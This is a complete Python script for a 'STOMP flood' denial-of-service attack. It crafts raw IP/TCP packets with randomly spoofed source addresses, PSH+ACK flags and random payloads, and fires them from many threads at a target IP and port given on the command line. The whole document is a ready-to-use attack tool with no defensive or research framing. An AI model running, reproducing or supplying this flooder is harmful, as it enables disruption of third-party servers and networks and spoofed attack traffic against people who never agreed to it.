#!/usr/bin/env python3

import socket
import random
import struct
import time
import sys
import threading
from concurrent.futures import ThreadPoolExecutor

class STOMPFlood:
    def __init__(self, target_ip, target_port=80, threads=100, duration=60):
        self.target_ip = target_ip
        self.target_port = target_port
        self.threads = threads
        self.duration = duration
        self.running = True
        self.sent = 0
        self.lock = threading.Lock()

    def checksum(self, data):
        if len(data) % 2 != 0:
            data += b'\x00'
        s = sum(struct.unpack('!%dH' % (len(data)//2), data))
        s = (s >> 16) + (s & 0xffff)
        s += s >> 16
        return ~s & 0xffff

    def create_socket(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            return s
        except PermissionError:
            print("[!] ต้องใช้ root/sudo")
            sys.exit(1)

    def build_ip_header(self, src_ip, dst_ip, proto, length):
        return struct.pack('!BBHHHBBH4s4s',
            0x45, 0, length, random.randint(0, 65535), 0, 0, 64, proto,
            socket.inet_aton(src_ip), socket.inet_aton(dst_ip))

    def build_tcp_header(self, src_port, dst_port, seq, ack, flags, window, payload_len):
        tcp = struct.pack('!HHLLBBHHH',
            src_port, dst_port, seq, ack,
            0x50, flags, window, 0, 0)
        pseudo = struct.pack('!4s4sBBH',
            socket.inet_aton(self.src_ip), socket.inet_aton(self.target_ip),
            0, socket.IPPROTO_TCP, len(tcp) + payload_len)
        tcp_checksum = self.checksum(pseudo + tcp + self.payload)
        return struct.pack('!HHLLBBHHH',
            src_port, dst_port, seq, ack,
            0x50, flags, window, 0, tcp_checksum)

    def send_stomp_packet(self):
        self.src_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        self.src_port = random.randint(1024, 65535)
        seq = random.randint(0, 0xffffffff)
        ack = random.randint(0, 0xffffffff)
        self.payload = random._urandom(768)
        flags = 0x18  # PSH+ACK

        ip_header = self.build_ip_header(self.src_ip, self.target_ip, socket.IPPROTO_TCP, 40 + len(self.payload))
        tcp_header = self.build_tcp_header(self.src_port, self.target_port, seq, ack, flags, 65535, len(self.payload))
        packet = ip_header + tcp_header + self.payload

        s = self.create_socket()
        s.sendto(packet, (self.target_ip, 0))
        s.close()

        with self.lock:
            self.sent += 1

    def worker(self):
        while self.running:
            self.send_stomp_packet()
            time.sleep(random.uniform(0.001, 0.01))

    def start(self):
        print(f"[*] Target: {self.target_ip}:{self.target_port}")
        print(f"[*] Threads: {self.threads} | Duration: {self.duration}s")
        print("[*] Starting STOMP Flood...")

        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = [executor.submit(self.worker) for _ in range(self.threads)]
            time.sleep(self.duration)
            self.running = False

        print(f"\n[*] Sent: {self.sent} packets")

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python3 stomp_flood.py <target_ip> <target_port> [threads] [duration]")
        sys.exit(1)

    target_ip = sys.argv[1]
    target_port = int(sys.argv[2])
    threads = int(sys.argv[3]) if len(sys.argv) > 3 else 100
    duration = int(sys.argv[4]) if len(sys.argv) > 4 else 60

    flood = STOMPFlood(target_ip, target_port, threads, duration)
    flood.start()